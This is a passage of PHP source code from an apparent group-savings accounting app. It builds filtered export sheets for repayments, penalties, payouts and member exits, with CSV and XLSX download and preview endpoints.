            $sql .= ' AND l.borrowerId = :uid';
            $params[':uid'] = (string) $scope['uid'];
        }
        $sql .= export_date_where('lp.paidAt', $filters, $params);
        if (($filters['statuses'] ?? null) !== null) {
            $sql .= export_in_list('lp.status', 'status', $filters['statuses'], $params);
        }
        $sql .= ' ORDER BY lp.paidAt ASC, lp.paymentId ASC';

        $stmt = $pdo->prepare($sql);
        $stmt->execute($params);

        $rows = [];
        while (($row = $stmt->fetch()) !== false) {
            $rows[] = [
                $row['borrowerName'],
                $row['loanNumber'],
                export_minor($row['amount']),
                export_minor($row['principalPortion']),
                export_minor($row['interestPortion']),
                export_minor($row['rolloverInterestPortion']),
                export_minor($row['penaltyPortion']),
                $row['status'],
                $row['paidAt'],
                $row['approvedAt'],
                $row['paymentMethod'],
                $row['notes'],
                $row['borrowerId'],
            ];
        }

        return [
            'name' => 'Repayments',
            'columns' => [
                ['header' => 'Borrower', 'type' => 'text', 'width' => 24],
                ['header' => 'Loan No.', 'type' => 'text', 'width' => 14],
                ['header' => 'Amount', 'type' => 'money', 'width' => 14],
                ['header' => 'Principal', 'type' => 'money', 'width' => 14],
                ['header' => 'Interest', 'type' => 'money', 'width' => 14],
                ['header' => 'Rollover Interest', 'type' => 'money', 'width' => 16],
                ['header' => 'Penalty', 'type' => 'money', 'width' => 12],
                ['header' => 'Status', 'type' => 'text', 'width' => 12],
                ['header' => 'Paid On', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Approved On', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Method', 'type' => 'text', 'width' => 14],
                ['header' => 'Notes', 'type' => 'text', 'width' => 30],
                ['header' => 'Member ID', 'type' => 'text', 'width' => 24],
            ],
            'rows' => $rows,
        ];
    }
}

if (!function_exists('export_rows_penalties')) {
    /**
     * RECORDED penalty settlements only (paid / waived / partial), labelled as
     * such; live unpaid accruals are not stored. filters: from/to (settledAt).
     */
    function export_rows_penalties(PDO $pdo, array $scope, array $filters): array
    {
        $sql = 'SELECT ps.settlementId, ps.uid, m.fullName, ps.loanId, l.loanNumber, ps.accruedFrom, '
            . 'ps.accruedTo, ps.daysCharged, ps.dailyAmount, ps.amountAccrued, ps.amountPaid, '
            . 'ps.amountWaived, ps.status, ps.waivedReason, ps.settledAt '
            . 'FROM penalty_settlements ps '
            . 'LEFT JOIN members m ON m.groupId = ps.groupId AND m.uid = ps.uid '
            . 'LEFT JOIN loans l ON l.loanId = ps.loanId AND l.groupId = ps.groupId '
            . 'WHERE ps.groupId = :groupId';
        $params = [':groupId' => (string) $scope['groupId']];
        if (($scope['uid'] ?? null) !== null) {
            $sql .= ' AND ps.uid = :uid';
            $params[':uid'] = (string) $scope['uid'];
        }
        $sql .= export_date_where('ps.settledAt', $filters, $params);
        $sql .= ' ORDER BY ps.settledAt ASC, ps.settlementId ASC';

        $stmt = $pdo->prepare($sql);
        $stmt->execute($params);

        $labels = ['paid' => 'Settled: paid', 'waived' => 'Settled: waived', 'partial' => 'Settled: partly paid',
            'reversed' => 'Reversed (entry undone)'];
        $rows = [];
        while (($row = $stmt->fetch()) !== false) {
            $rows[] = [
                $row['fullName'],
                $row['loanId'] === null ? 'Contribution penalty' : 'Loan penalty',
                $row['loanNumber'],
                $labels[(string) $row['status']] ?? ('Settled: ' . $row['status']),
                $row['accruedFrom'],
                $row['accruedTo'],
                (int) $row['daysCharged'],
                export_minor($row['dailyAmount']),
                export_minor($row['amountAccrued']),
                export_minor($row['amountPaid']),
                export_minor($row['amountWaived']),
                $row['waivedReason'],
                $row['settledAt'],
                $row['uid'],
            ];
        }

        return [
            'name' => 'Penalties',
            'columns' => [
                ['header' => 'Member', 'type' => 'text', 'width' => 24],
                ['header' => 'Penalty For', 'type' => 'text', 'width' => 20],
                ['header' => 'Loan No.', 'type' => 'text', 'width' => 14],
                ['header' => 'Settlement', 'type' => 'text', 'width' => 20],
                ['header' => 'Accrued From', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Accrued To', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Days Charged', 'type' => 'int', 'width' => 12],
                ['header' => 'Daily Amount', 'type' => 'money', 'width' => 14],
                ['header' => 'Accrued', 'type' => 'money', 'width' => 14],
                ['header' => 'Paid', 'type' => 'money', 'width' => 14],
                ['header' => 'Waived', 'type' => 'money', 'width' => 14],
                ['header' => 'Waiver Reason', 'type' => 'text', 'width' => 30],
                ['header' => 'Settled On', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Member ID', 'type' => 'text', 'width' => 24],
            ],
            'rows' => $rows,
        ];
    }
}

if (!function_exists('export_rows_payouts_exits')) {
    /**
     * cycle_payouts rows (Payout (gross) = payoutAmount, Loan Offset next to
     * it) then member exit settlements (members.exitSettledAt NOT NULL), told
     * apart by the Source column. Two queries merged here (no UNION, so the
     * date params are never bound twice). filters: from/to on
     * cycle_payouts.settledAt / members.exitSettledAt (a draft payout with no
     * settledAt drops out under a date filter).
     */
    function export_rows_payouts_exits(PDO $pdo, array $scope, array $filters): array
    {
        $uid = $scope['uid'] ?? null;
        $day = static fn ($v): ?string => ($v === null || $v === '') ? null : substr((string) $v, 0, 10);

        $sql = 'SELECT cp.uid, m.fullName, cp.cycleStartDate, cp.cycleEndDate, cp.status, cp.payoutAmount, '
            . 'cp.loanOffsetAmount, cp.settledAt '
            . 'FROM cycle_payouts cp '
            . 'LEFT JOIN members m ON m.groupId = cp.groupId AND m.uid = cp.uid '
            . 'WHERE cp.groupId = :groupId';
        $params = [':groupId' => (string) $scope['groupId']];
        if ($uid !== null) {
            $sql .= ' AND cp.uid = :uid';
            $params[':uid'] = (string) $uid;
        }
        $sql .= export_date_where('cp.settledAt', $filters, $params);
        $sql .= ' ORDER BY cp.cycleStartDate ASC, m.fullName ASC, cp.payoutId ASC';
        $stmt = $pdo->prepare($sql);
        $stmt->execute($params);

        $rows = [];
        while (($row = $stmt->fetch()) !== false) {
            $rows[] = [
                'Cycle payout',
                $row['fullName'],
                $day($row['cycleStartDate']),
                $day($row['cycleEndDate']),
                $row['status'],
                export_minor($row['payoutAmount']),
                export_minor($row['loanOffsetAmount']),
                null,
                null,
                $row['settledAt'],
                $row['uid'],
            ];
        }

        $sql = 'SELECT uid, fullName, exitReason, exitSettledAmount, exitLoanWrittenOff, exitSettledAt '
            . 'FROM members WHERE groupId = :groupId AND exitSettledAt IS NOT NULL';
        $params = [':groupId' => (string) $scope['groupId']];
        if ($uid !== null) {
            $sql .= ' AND uid = :uid';
            $params[':uid'] = (string) $uid;
        }
        $sql .= export_date_where('exitSettledAt', $filters, $params);
        $sql .= ' ORDER BY exitSettledAt ASC, uid ASC';
        $stmt = $pdo->prepare($sql);
        $stmt->execute($params);

        while (($row = $stmt->fetch()) !== false) {
            $rows[] = [
                'Member exit',
                $row['fullName'],
                null,
                null,
                $row['exitReason'] === null ? 'exit' : 'exit: ' . $row['exitReason'],
                null,
                null,
                export_minor($row['exitSettledAmount']),
                export_minor($row['exitLoanWrittenOff']),
                $row['exitSettledAt'],
                $row['uid'],
            ];
        }

        return [
            'name' => 'Payouts and Exits',
            'columns' => [
                ['header' => 'Source', 'type' => 'text', 'width' => 14],
                ['header' => 'Member', 'type' => 'text', 'width' => 24],
                ['header' => 'Cycle Start', 'type' => 'date', 'width' => 12],
                ['header' => 'Cycle End', 'type' => 'date', 'width' => 12],
                ['header' => 'Status', 'type' => 'text', 'width' => 18],
                ['header' => 'Payout (gross)', 'type' => 'money', 'width' => 16],
                ['header' => 'Loan Offset', 'type' => 'money', 'width' => 14],
                ['header' => 'Exit Settled Amount', 'type' => 'money', 'width' => 18],
                ['header' => 'Exit Loan Written Off', 'type' => 'money', 'width' => 18],
                ['header' => 'Settled On', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Member ID', 'type' => 'text', 'width' => 24],
            ],
            'rows' => $rows,
        ];
    }
}

if (!function_exists('export_cycle_presets')) {
    /**
     * From/to presets: the current cycle from group_rules (cycle_window) and
     * the distinct cycle_payouts windows, as Y-m-d (a missing end -> to null).
     * Group-level dates only, no member data.
     */
    function export_cycle_presets(PDO $pdo, string $groupId): array
    {
        $out = [];
        $seen = [];
        $add = static function (?string $from, ?string $to, bool $current) use (&$out, &$seen): void {
            $from = ($from === null || $from === '') ? null : substr($from, 0, 10);
            $to = ($to === null || $to === '') ? null : substr($to, 0, 10);
            if ($from === null) {
                return;
            }
            $key = $from . '|' . ($to ?? '');
            if (isset($seen[$key])) {
                return;
            }
            $seen[$key] = true;
            $out[] = [
                'label' => ($current ? 'Current cycle: ' : 'Cycle: ') . $from . ' to ' . ($to ?? 'open'),
                'from' => $from,
                'to' => $to,
                'current' => $current,
            ];
        };

        [$start, $end] = cycle_window($pdo, $groupId);
        $add($start, $end, true);

        $stmt = $pdo->prepare(
            'SELECT DISTINCT cycleStartDate, cycleEndDate FROM cycle_payouts '
            . 'WHERE groupId = :groupId ORDER BY cycleStartDate DESC, cycleEndDate DESC'
        );
        $stmt->execute([':groupId' => $groupId]);
        foreach ($stmt->fetchAll() as $row) {
            $add((string) $row['cycleStartDate'], (string) $row['cycleEndDate'], false);
        }
        return $out;
    }
}

if (!function_exists('export_workbook_sheets')) {
    /**
     * THE one builder for exports.workbook and exports.preview.
     * $caller = require_role() result {uid, role}; $filters =
     * export_parse_request(EXPORT_WORKBOOK_FILTERS) + ['groupId' => ...].
     * Resolves the scope itself (member forced to own uid / 403; admin's
     * unknown uid 404), so no caller can skip it.
     *
     * @return array{scope:array, echo:array, sheets:array, summary:array}
     */
    function export_workbook_sheets(PDO $pdo, array $caller, array $filters): array
    {
        $groupId = (string) $filters['groupId'];
        $scope = export_resolve_scope($pdo, $groupId, $caller, $filters['uid'] ?? null);
        $isAdmin = in_array((string) $caller['role'], EXPORT_ADMIN_ROLES, true);
        $types = $filters['types'] ?? null;
        $wants = static fn (array $match): bool => $types === null || array_intersect($match, $types) !== [];

        $sheets = [];
        if ($wants(EXPORT_PAYMENT_TYPES)) {
            $sheet = export_rows_payments($pdo, $scope, $filters);
            $sheet['name'] = 'Contributions';
            $sheets[] = $sheet;
        }
        if ($wants(['loan_repayment'])) {
            $sheets[] = export_rows_loans($pdo, $scope, $filters);
            $sheets[] = export_rows_repayments($pdo, $scope, $filters);
        }
        if ($wants(['penalty'])) {
            $sheets[] = export_rows_penalties($pdo, $scope, $filters);
        }
        if ($types === null) {
            $sheets[] = export_rows_payouts_exits($pdo, $scope, $filters);
            if ($isAdmin) {
                $sheets[] = export_rows_members($pdo, $scope, $filters);
            }
        }

        $memberName = null;
        if ($scope['uid'] !== null) {
            $stmt = $pdo->prepare('SELECT fullName FROM members WHERE groupId = :groupId AND uid = :uid LIMIT 1');
            $stmt->execute([':groupId' => $groupId, ':uid' => (string) $scope['uid']]);
            $name = $stmt->fetchColumn();
            $memberName = $name === false ? null : (string) $name;
        }

        $echo = [
            'format' => (string) ($filters['format'] ?? 'xlsx'),
            'from' => $filters['from'] ?? null,
            'to' => $filters['to'] ?? null,
            'uid' => $scope['uid'],
            'memberName' => $memberName,
            'types' => $types,
            'statuses' => $filters['statuses'] ?? null,
        ];

        // Summary: filter echo, then per sheet the row count and each money
        // column's total, summed here in int minor units (nulls skipped).
        $s = [];
        $s[] = ['Filter', 'From', $echo['from'] ?? 'Any date', null, null];
        $s[] = ['Filter', 'To', $echo['to'] ?? 'Any date', null, null];
        $s[] = ['Filter', 'Member', $scope['uid'] === null ? 'All members'
            : (($memberName ?? '') . ' (' . $scope['uid'] . ')'), null, null];
        $s[] = ['Filter', 'Type', $types === null ? 'All types' : implode(', ', $types), null, null];
        $s[] = ['Filter', 'Status', $echo['statuses'] === null ? 'All statuses' : implode(', ', $echo['statuses']),
            null, null];
        foreach ($sheets as $sheet) {
            $s[] = [$sheet['name'], 'Rows', null, count($sheet['rows']), null];
            foreach ($sheet['columns'] as $i => $col) {
                if (($col['type'] ?? 'text') !== 'money') {
                    continue;
                }
                $sum = 0;
                foreach ($sheet['rows'] as $row) {
                    if ($row[$i] !== null) {
                        $sum += (int) $row[$i];
                    }
                }
                $s[] = [$sheet['name'], 'Total ' . $col['header'], null, null, $sum];
            }
        }
        $notes = [
            'Totals add every row shown on that sheet, whatever its status. Filter status "approved" for verified money only.',
            'The status filter applies to Contributions and Repayments only.',
            'Rows with no date (an unpaid contribution, a payout not yet settled) drop out when a From or To date is set, and an "unpaid" contribution drops out under any status filter.',
            'Penalties lists recorded settlements only (paid, waived or partly paid). Penalties still accruing are not stored and are not listed.',
            'Payout (gross) is the payout before the Loan Offset is taken off.',
            'A type filter shows only the sheets for those types (Loans and Repayments go with loan_repayment); Payouts and Exits' . ($isAdmin ? ' and Members' : '') . ' show only with no type filter.',
        ];
        foreach ($notes as $note) {
            $s[] = ['Note', '', $note, null, null];
        }

        $summary = [
            'name' => 'Summary',
            'columns' => [
                ['header' => 'Section', 'type' => 'text', 'width' => 20],
                ['header' => 'Item', 'type' => 'text', 'width' => 28],
                ['header' => 'Value', 'type' => 'text', 'width' => 60],
                ['header' => 'Rows', 'type' => 'int', 'width' => 10],
                ['header' => 'Total', 'type' => 'money', 'width' => 16],
            ],
            'rows' => $s,
        ];

        return ['scope' => $scope, 'echo' => $echo, 'sheets' => $sheets, 'summary' => $summary];
    }
}

if (!function_exists('export_emit_sections_csv')) {
    /**
     * A multi-sheet workbook as ONE CSV: per sheet a title line (the sheet
     * name), its header row, its rows, then a blank line. Every cell goes
     * through the formula guard; money via money_from_minor.
     */
    function export_emit_sections_csv(string $name, string $groupId, array $sheets): void
    {
        $out = fopen('php://temp', 'r+');
        foreach (array_values($sheets) as $n => $sheet) {
            if ($n > 0) {
                fwrite($out, "\n");
            }
            $types = array_map(static fn ($c) => (string) ($c['type'] ?? 'text'), $sheet['columns']);
            export_csv_row($out, [(string) $sheet['name']]);
            export_csv_row($out, array_map(static fn ($c) => (string) $c['header'], $sheet['columns']));
            foreach ($sheet['rows'] as $row) {
                $cells = [];
                foreach ($row as $i => $v) {
                    $cells[] = export_csv_value($v, $types[$i] ?? 'text');
                }
                export_csv_row($out, $cells);
            }
        }
        rewind($out);
        $bytes = (string) stream_get_contents($out);
        fclose($out);
        file_download($bytes, 'text/csv; charset=utf-8', export_filename($name, $groupId, 'csv'));
    }
}

if (!function_exists('export_workbook')) {
    /**
     * GET exports.workbook — the filtered accounting workbook (.xlsx default,
     * or one sectioned .csv). Filters: format, from, to, uid, type, status.
     */
    function export_workbook(): void
    {
        $groupId = export_require_group_id();
        $filters = export_parse_request(EXPORT_WORKBOOK_FILTERS);

        $caller = require_role($groupId, EXPORT_ANY_MEMBER_ROLES);

        $pdo = getDbConnection();
        $book = export_workbook_sheets($pdo, $caller, $filters + ['groupId' => $groupId]);
        $sheets = array_merge([$book['summary']], $book['sheets']);

        if ($filters['format'] === 'csv') {
            export_emit_sections_csv('accounting', $groupId, $sheets);
            return;
        }
        export_emit('accounting', $groupId, 'xlsx', $sheets);
    }
}

if (!function_exists('export_preview')) {
    /**
     * GET exports.preview — the same filters as exports.workbook; returns the
     * per-sheet row counts of the very sheets the file would hold, the filter
     * echo and the cycle presets.
     */
    function export_preview(): void
    {
        $groupId = export_require_group_id();
        $filters = export_parse_request(EXPORT_WORKBOOK_FILTERS);

        $caller = require_role($groupId, EXPORT_ANY_MEMBER_ROLES);

        $pdo = getDbConnection();
        $book = export_workbook_sheets($pdo, $caller, $filters + ['groupId' => $groupId]);

        $counts = [];
        foreach ($book['sheets'] as $sheet) {
            $counts[] = ['name' => $sheet['name'], 'rows' => count($sheet['rows'])];
        }
        json_response([
            'filters' => $book['echo'],
            'sheets' => $counts,
            'cycles' => export_cycle_presets($pdo, $groupId),
        ]);
    }
}
